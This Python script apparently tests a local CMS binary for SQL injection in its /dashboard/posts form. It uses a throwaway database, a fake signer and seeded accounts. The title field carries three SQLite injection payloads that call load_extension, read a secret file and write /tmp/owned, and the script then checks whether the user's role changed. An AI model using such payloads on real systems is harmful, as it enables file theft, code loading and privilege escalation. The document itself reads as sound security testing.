# Test SQL injection in /dashboard/posts using dummy runtime and stock web with fake signer.
import os, subprocess, time, requests, threading, json, socketserver, http.server, sqlite3, hashlib, secrets, shutil
from pathlib import Path
ROOT=Path('work/dist/dist').resolve(); BIN=ROOT/'bin/whcms-web'; BASE=Path('/tmp/whcmssqli'); PORT=18480; SIGNER_PORT=19480
if BASE.exists(): shutil.rmtree(BASE)
for d in ['data','config','logs','uploads','run']: (BASE/d).mkdir(parents=True,exist_ok=True)
(BASE/'config/uov_public.bin').write_bytes(b'WHUOV10\0'+bytes([251,16,24,40])+secrets.token_bytes(16)+bytes(16*(1+40+820)))
(BASE/'run/signer_secret').write_text('dummysecret'); (BASE/'run/uov_private.json').write_text('{}')
con=sqlite3.connect(BASE/'data/whcms.sqlite'); con.executescript('CREATE TABLE users(id integer primary key autoincrement,username text unique not null,role text not null,password_hash text not null);CREATE TABLE posts(id integer primary key autoincrement,title text not null,body text not null,public integer not null,author text not null,created_at text not null);')
for u,r,pw in [('whale','admin','whalepw'),('reader','member','readerpw')]: con.execute('insert into users(username,role,password_hash) values(?,?,?)',(u,r,hashlib.sha256(pw.encode()).hexdigest()))
con.commit(); con.close()
class H(http.server.BaseHTTPRequestHandler):
 def do_POST(self):
  self.rfile.read(int(self.headers.get('content-length','0') or 0)); d=b'{"token":"FAKE.TOKEN"}'; self.send_response(200); self.send_header('content-type','application/json'); self.send_header('content-length',str(len(d))); self.end_headers(); self.wfile.write(d)
 def log_message(self,*a): pass
socketserver.TCPServer.allow_reuse_address=True; srv=socketserver.TCPServer(('127.0.0.1',SIGNER_PORT),H); threading.Thread(target=srv.serve_forever,daemon=True).start()
env=os.environ.copy(); env.update(dict(APP_ROOT=str(ROOT),DATA_DIR=str(BASE/'data'),CONFIG_DIR=str(BASE/'config'),LOG_DIR=str(BASE/'logs'),UPLOAD_DIR=str(BASE/'uploads'),DB_PATH=str(BASE/'data/whcms.sqlite'),PUBLIC_KEY_PATH=str(BASE/'config/uov_public.bin'),PRIVATE_KEY_PATH=str(BASE/'run/uov_private.json'),SIGNER_SECRET_PATH=str(BASE/'run/signer_secret'),SIGNER_URL=f'http://127.0.0.1:{SIGNER_PORT}',HTTP_PORT=str(PORT),WS_SOCKET_PATH=str(BASE/'run/whws.sock')))
p=subprocess.Popen([str(BIN)],env=env,stdout=open(BASE/'web.log','wb'),stderr=subprocess.STDOUT)
try:
 for _ in range(50):
  try: requests.get(f'http://127.0.0.1:{PORT}/',timeout=.2); break
  except Exception: time.sleep(.1)
 s=requests.Session(); print('login',s.get(f'http://127.0.0.1:{PORT}/login',params={'username':'reader','password':'readerpw'},allow_redirects=False).status_code)
 payloads=[
  ("x',(select\nload_extension('/lib/x')),1,'whale',0)--", 'B'),
  ("x',(select\nreadfile('/tmp/whcmssqli/run/signer_secret')),1,'whale',0)--", 'B'),
  ("x',(select\nwritefile('/tmp/owned','x')),1,'whale',0)--", 'B'),
 ]
 for t,b in payloads:
  r=s.post(f'http://127.0.0.1:{PORT}/dashboard/posts',data={'title':t,'body':b},allow_redirects=False)
  print('post',repr(t),repr(b),r.status_code,r.headers.get('location')); print(r.text[:1000].replace('\n',' '))
 con=sqlite3.connect(BASE/'data/whcms.sqlite')
 print('users',list(con.execute('select * from users')))
 print('posts',list(con.execute('select id,title,body,public,author,created_at from posts')))
 con.close()
 # refresh dashboard token body after possible role update
 r=s.get(f'http://127.0.0.1:{PORT}/dashboard')
 print('dash role snippets', r.text[r.text.find('Role'):r.text.find('Role')+300], 'admin?' , 'admin' in r.text[:1000])
finally:
 p.terminate();
 try:p.wait(2)
 except: p.kill()
 srv.shutdown()
 print('WEBLOG\n', (BASE/'web.log').read_text(errors='replace')[:8000])
